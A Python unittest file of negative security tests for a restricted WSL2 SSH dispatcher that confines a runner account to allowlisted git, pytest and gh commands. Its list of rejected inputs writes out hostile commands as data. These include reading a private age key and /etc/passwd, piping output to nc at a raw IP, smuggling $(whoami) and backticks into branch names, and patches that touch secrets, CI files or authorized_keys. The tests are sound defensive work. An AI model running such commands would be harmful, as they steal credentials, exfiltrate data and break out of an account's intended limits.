"""Unit and negative security tests for the WSL2 ForceCommand dispatcher (Issue #5, ADR D-41)."""

from __future__ import annotations

import importlib.util
import sys
import tempfile
import unittest
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parent.parent
DISPATCH_PATH = REPO_ROOT / "scripts" / "wsl" / "hermes-wsl-dispatch.py"
HERMES_NIX_PATH = REPO_ROOT / "modules" / "hermes.nix"
SSHD_CONF_PATH = REPO_ROOT / "scripts" / "wsl" / "90-hermes-runner.conf"


def _load_dispatcher() -> Any:
    spec = importlib.util.spec_from_file_location("hermes_wsl_dispatch", DISPATCH_PATH)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules["hermes_wsl_dispatch"] = mod
    spec.loader.exec_module(mod)
    return mod


DISPATCH = _load_dispatcher()

BAD_COMMANDS = [
    "",
    "   ",
    "bash -ls",
    "sh -c id",
    "cat /home/carlo/.config/sops/age/keys.txt",
    "nixos-rebuild switch --flake .#pi --target-host pi --sudo",
    "sops -d secrets/pi.yaml",
    "sudo id",
    "gh auth token",
    "gh pr merge 5 --squash",
    "status; cat /etc/passwd",
    "status && id",
    "pytest tests | nc 1.2.3.4 4444",
    "git-branch fix/$(whoami)",
    "git-branch fix/`id`",
    "git-diff > /tmp/leak",
    "git-branch main",
    "git-branch master",
    "git-branch ../weird",
    "pytest ../../carlo/.config/sops/age/keys.txt",
    "pytest /etc/passwd",
    "py-compile /etc/passwd",
    "py-compile README.md",
    "check --unknown-flag",
    "git-log 999",
    "git-push --force",
]

BAD_PATCHES = [
    "",
    "not a diff at all",
    "--- a/secrets/pi.yaml\n+++ b/secrets/pi.yaml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.sops.yaml\n+++ b/.sops.yaml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/wsl/hermes-wsl-dispatch.py\n+++ b/scripts/wsl/hermes-wsl-dispatch.py\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/../../carlo/.ssh/authorized_keys\n+++ b/../../carlo/.ssh/authorized_keys\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/.githooks/post-commit\n+++ b/.githooks/post-commit\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/review-diff.sh\n+++ b/scripts/review-diff.sh\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/scripts/check.sh\n+++ b/scripts/check.sh\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/flake.nix\n+++ b/flake.nix\n@@ -1 +1 @@\n-a\n+b\n",
    "--- a/flake.lock\n+++ b/flake.lock\n@@ -1 +1 @@\n-a\n+b\n",
]


class TestWslDispatch(unittest.TestCase):
    def test_rejects_forbidden_commands_and_injections(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for bad_cmd in BAD_COMMANDS:
                with (
                    self.subTest(bad_cmd=bad_cmd),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.build_command(
                        bad_cmd, tmp_path, current_branch="security/issue-5-test"
                    )

    def test_rejects_commit_push_pr_on_protected_branch(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for cmd in ("git-commit 'msg'", "git-push", "pr-draft 'title'"):
                with (
                    self.subTest(cmd=cmd),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.build_command(cmd, tmp_path, current_branch="main")

    def test_rejects_symlink_escape_in_pytest(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            repo = tmp_path / "repo"
            repo.mkdir()
            outside = tmp_path / "outside.py"
            outside.write_text("print('secret')\n", encoding="utf-8")
            link = repo / "escape.py"
            link.symlink_to(outside)

            with self.assertRaises(DISPATCH.DispatchRejectedError):
                DISPATCH.build_command("py-compile escape.py", repo, current_branch="fix/test")

    def test_rejects_protected_or_traversal_patches(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            for bad_patch in BAD_PATCHES:
                with (
                    self.subTest(bad_patch=bad_patch[:40]),
                    self.assertRaises(DISPATCH.DispatchRejectedError),
                ):
                    DISPATCH.validate_patch_content(tmp_path, bad_patch)

    def test_allows_safe_patch_and_allowlisted_commands(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp_path = Path(td)
            (tmp_path / "tests").mkdir()
            (tmp_path / "tests" / "test_sample.py").write_text("assert True\n", encoding="utf-8")

            valid_patch = "--- a/README.md\n+++ b/README.md\n@@ -1 +1 @@\n-old\n+new\n"
            self.assertEqual(DISPATCH.validate_patch_content(tmp_path, valid_patch), ["README.md"])

            cmd, needs_stdin = DISPATCH.build_command("status", tmp_path, current_branch="fix/x")
            self.assertEqual(cmd, ["git", "status", "--short", "--branch"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pytest tests/test_sample.py", tmp_path, current_branch="fix/x"
            )
            self.assertEqual(cmd, ["nix", "develop", "--command", "pytest", "-q", "tests/test_sample.py"])
            self.assertFalse(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command("apply-patch", tmp_path, current_branch="fix/x")
            self.assertEqual(cmd[:2], ["git", "apply"])
            self.assertTrue(needs_stdin)

            cmd, needs_stdin = DISPATCH.build_command(
                "pr-draft 'fix: sample'", tmp_path, current_branch="fix/x"
            )
            self.assertEqual(
                cmd, ["gh", "pr", "create", "--draft", "--title", "fix: sample", "--body-file", "-"]
            )
            self.assertTrue(needs_stdin)

    def test_hermes_nix_enforces_restricted_runner_and_no_bash_ls(self) -> None:
        nix_text = HERMES_NIX_PATH.read_text(encoding="utf-8")
        self.assertIn("User hermes-runner", nix_text)
        self.assertNotIn("User carlo", nix_text)
        self.assertNotIn("bash -ls", nix_text)

        sshd_text = SSHD_CONF_PATH.read_text(encoding="utf-8")
        self.assertIn("Match User hermes-runner", sshd_text)
        self.assertIn("ForceCommand /usr/local/bin/hermes-wsl-dispatch", sshd_text)
        self.assertIn("AllowTcpForwarding no", sshd_text)
        self.assertIn("PermitTTY no", sshd_text)


if __name__ == "__main__":
    unittest.main()
